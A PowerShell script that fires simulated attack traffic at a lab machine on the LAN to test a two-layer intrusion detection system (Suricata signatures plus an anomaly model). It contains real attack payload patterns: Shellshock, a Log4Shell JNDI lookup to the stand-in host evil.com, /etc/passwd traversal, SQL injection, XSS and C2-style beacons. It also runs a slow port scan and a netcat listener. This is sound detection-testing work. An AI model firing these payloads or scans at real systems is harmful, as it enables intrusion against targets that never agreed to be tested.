# Fires a handful of distinct attack-pattern probes at a target on the LAN: steps 1-6 are
# signature-shaped payloads for Layer 1 (Suricata); steps 7-8 are flow-statistic anomalies with
# no matching signature, for Layer 2 (the benign-only-trained Isolation Forest) -- both exist to
# show L1 and L2 catching different things on the same two devices.
# Run this on the ATTACKER machine (Windows), pointed at the NIDPS laptop's IP.
#
# Usage: .\attack_sim.ps1 -Target <target-ip> [-Port 8000] [-OddPort 31337]

param(
    [Parameter(Mandatory = $true)][string]$Target,
    [int]$Port = 8000,
    [int]$OddPort = 31337
)

$ErrorActionPreference = "SilentlyContinue"
$base = "http://${Target}:${Port}"

function Invoke-Probe {
    param([string]$Uri, [hashtable]$Headers)
    try {
        if ($Headers) {
            Invoke-WebRequest -Uri $Uri -Headers $Headers -TimeoutSec 3 -UseBasicParsing | Out-Null
        } else {
            Invoke-WebRequest -Uri $Uri -TimeoutSec 3 -UseBasicParsing | Out-Null
        }
    } catch {
        # Expected -- there's no real backend behind most of these paths. We only care that the
        # request actually went out on the wire.
    }
}

Write-Host "== Make sure a target web server is listening (on the laptop, in another terminal): =="
Write-Host "   python3 -m http.server $Port"
Write-Host ""
Read-Host "Press enter once that's running"

Write-Host "[1/8] Shellshock-style payload..."
Invoke-Probe -Uri "$base/cgi-bin/test.cgi" -Headers @{ "User-Agent" = "() { :; }; echo vulnerable" }
Start-Sleep -Seconds 1

Write-Host "[2/8] Log4Shell-style JNDI probe..."
Invoke-Probe -Uri "$base/`${jndi:ldap://evil.com/a}"
Start-Sleep -Seconds 1

Write-Host "[3/8] Directory traversal..."
Invoke-Probe -Uri "$base/../../../../etc/passwd"
Start-Sleep -Seconds 1

Write-Host "[4/8] SQL injection pattern..."
Invoke-Probe -Uri "$base/?id=1' OR '1'='1"
Start-Sleep -Seconds 1

Write-Host "[5/8] XSS pattern..."
Invoke-Probe -Uri "$base/?q=<script>alert(1)</script>"
Start-Sleep -Seconds 1

Write-Host "[6/8] Simulated C2 beacon (5 periodic check-ins to a known-bad-style URI)..."
for ($i = 0; $i -lt 5; $i++) {
    Invoke-Probe -Uri "$base/gate.php?id=$(Get-Random)"
    Start-Sleep -Seconds 3
}
Start-Sleep -Seconds 1

Write-Host "[7/8] Slow/low-and-slow port scan (one port every 4s, no signature-triggering burst)..."
$ports = 21, 22, 23, 25, 53, 110, 139, 143, 443, 445, 993, 995, 1433, 3306, 3389, 5900, 8080, 8443
foreach ($p in $ports) {
    $client = New-Object System.Net.Sockets.TcpClient
    try {
        $task = $client.ConnectAsync($Target, $p)
        if ($task.Wait(1000) -and $client.Connected) {
            Write-Host "      $p open"
        }
    } catch {
    } finally {
        $client.Close()
    }
    Start-Sleep -Seconds 4
}
Start-Sleep -Seconds 1

Write-Host "[8/8] Unusual-port bulk transfer (anomalous volume/port for this baseline)..."
Write-Host "      On the laptop, in another terminal, first run:  nc -lvp $OddPort > /dev/null"
Read-Host "      Press enter once that's listening"

$client = New-Object System.Net.Sockets.TcpClient
$client.Connect($Target, $OddPort)
$stream = $client.GetStream()
$rng = New-Object System.Random
$buf = New-Object byte[] 65536
$total = 20MB
$sent = 0
while ($sent -lt $total) {
    $rng.NextBytes($buf)
    $stream.Write($buf, 0, $buf.Length)
    $sent += $buf.Length
}
$stream.Flush()
$client.Close()

Write-Host ""
Write-Host "Done. Check the dashboard / 'SELECT * FROM verdict ORDER BY verdict_id DESC LIMIT 10' on the laptop."
